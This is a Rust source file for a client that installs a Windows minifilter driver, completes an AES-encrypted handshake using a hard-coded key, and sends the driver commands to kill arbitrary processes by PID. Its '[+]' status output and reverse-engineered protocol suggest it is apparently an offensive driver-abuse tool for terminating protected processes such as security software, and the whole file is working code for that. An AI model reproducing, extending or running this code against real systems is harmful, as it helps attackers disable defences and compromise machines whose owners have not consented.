use crate::minifilter::{MinifilterConfig, MinifilterManager};
use crate::filterport::FilterPortClient;
use crate::utils::{to_wide_chars, StartType};
use aes::Aes256;
use aes::cipher::{BlockCipherEncrypt, KeyInit};
use std::io;
use std::path::Path;
use std::ptr::{null, null_mut};
use windows_sys::Win32::Foundation::{CloseHandle, HANDLE, S_OK};
use windows_sys::Win32::Storage::InstallableFileSystems::{FilterConnectCommunicationPort, FilterSendMessage};


const PORT_NAME: &str = "\\{39341D19-B97D-4969-ADCE-4C7E934FDF49}";
const AES_KEY: &[u8; 32] = b"UOv&NoA&C&OkWRh%Ezp4OgRX_ke$R4QH";

/// Encrypt data using AES-256 in ECB mode with PKCS#7 padding.
fn aes_encrypt(data: &[u8]) -> Vec<u8> {
    let cipher = Aes256::new(AES_KEY.into());

    let pos = data.len();
    let rem = 16 - (pos % 16);

    let mut buf = vec![0u8; pos + rem];
    buf[..pos].copy_from_slice(data);

    for byte in buf.iter_mut().skip(pos) {
        *byte = rem as u8;
    }

    let (blocks, remainder) = buf.as_chunks_mut::<16>();
    debug_assert!(remainder.is_empty());
    for block in blocks {
        cipher.encrypt_block(block.into());
    }

    buf
}

pub struct UsafeClient {
    inner: FilterPortClient,
}

impl UsafeClient {
    pub fn new(service_name: &str, driver_path: impl AsRef<Path>) -> io::Result<Self> {
        let path = driver_path.as_ref();
        if !path.exists() {
            return Err(io::Error::new(
                io::ErrorKind::NotFound,
                format!("Driver file not found: {:?}", path),
            ));
        }

        let config = MinifilterConfig::new(service_name, path, "220000")
            .with_start_type(StartType::Demand);
        let driver_manager = MinifilterManager::new(config);

        if let Err(error) = driver_manager.install_and_start() {
            let _ = driver_manager.uninstall();
            return Err(error);
        }
        println!("[+] Driver installed and started");

        let h_port = match Self::connect_and_handshake() {
            Ok(h) => h,
            Err(e) => {
                let _ = driver_manager.uninstall();
                return Err(e);
            }
        };

        Ok(Self {
            inner: FilterPortClient {
                driver_manager,
                h_port,
                uninstalled: false,
            },
        })
    }

    fn connect_and_handshake() -> io::Result<HANDLE> {
        unsafe {
            let port_name_wide = to_wide_chars(PORT_NAME);
            let mut h_port: HANDLE = null_mut();
            let status = FilterConnectCommunicationPort(
                port_name_wide.as_ptr(),
                0,
                null(),
                0,
                null(),
                &mut h_port,
            );
            if status != S_OK {
                return Err(io::Error::other(format!(
                    "FilterConnectCommunicationPort failed: 0x{:08X}",
                    status as u32
                )));
            }
            println!("[+] Connected to port");

            // handshake
            let mut handshake = Vec::with_capacity(36);
            handshake.extend_from_slice(&0x55484C4Fu32.to_le_bytes()); // OLHU
            handshake.extend_from_slice(&0x55465345u32.to_le_bytes()); // ESFU
            handshake.extend_from_slice(&0x00000007u32.to_le_bytes());
            handshake.extend_from_slice(&0x0000000220260824u64.to_le_bytes());
            handshake.extend_from_slice(&0x0000006Fu32.to_le_bytes());
            handshake.extend_from_slice(&0xC29EEA01u32.to_le_bytes());
            handshake.extend_from_slice(&0x0000000000000000u64.to_le_bytes());

            let cipher = aes_encrypt(&handshake);
            let mut out_buf = vec![0u8; 64];
            let mut bytes_returned: u32 = 0;

            let status_hs = FilterSendMessage(
                h_port,
                cipher.as_ptr() as *const _,
                cipher.len() as u32,
                out_buf.as_mut_ptr() as *mut _,
                64,
                &mut bytes_returned,
            );

            if status_hs != S_OK {
                CloseHandle(h_port);
                return Err(io::Error::other(format!(
                    "Handshake failed: 0x{:08X}",
                    status_hs
                )));
            }

            // activate
            let mut activate_cmd = [0u8; 16];
            activate_cmd[0..4].copy_from_slice(&0x7576u32.to_le_bytes());
            let cipher_act = aes_encrypt(&activate_cmd);

            let status_act = FilterSendMessage(
                h_port,
                cipher_act.as_ptr() as *const _,
                cipher_act.len() as u32,
                out_buf.as_mut_ptr() as *mut _,
                64,
                &mut bytes_returned,
            );

            if status_act != S_OK {
                CloseHandle(h_port);
                return Err(io::Error::other(format!(
                    "Activate failed: 0x{:08X}",
                    status_act
                )));
            }

            Ok(h_port)
        }
    }

    pub fn kill_process(&self, target_pid: u32) -> io::Result<()> {
        let mut kill_cmd = [0u8; 12];
        kill_cmd[0..4].copy_from_slice(&0x757Bu32.to_le_bytes());
        kill_cmd[4..8].copy_from_slice(&target_pid.to_le_bytes());
        kill_cmd[8..12].copy_from_slice(&0u32.to_le_bytes());

        let cipher = aes_encrypt(&kill_cmd);
        let (status, _) = self.inner.send_raw_with_out(&cipher, 64);

        if status == S_OK {
            Ok(())
        } else {
            Err(io::Error::other(format!(
                "Kill command failed for PID {}: 0x{:08X}",
                target_pid, status
            )))
        }
    }

    #[allow(dead_code)]
    pub fn uninstall(&mut self) -> io::Result<()> {
        self.inner.uninstall()
    }
}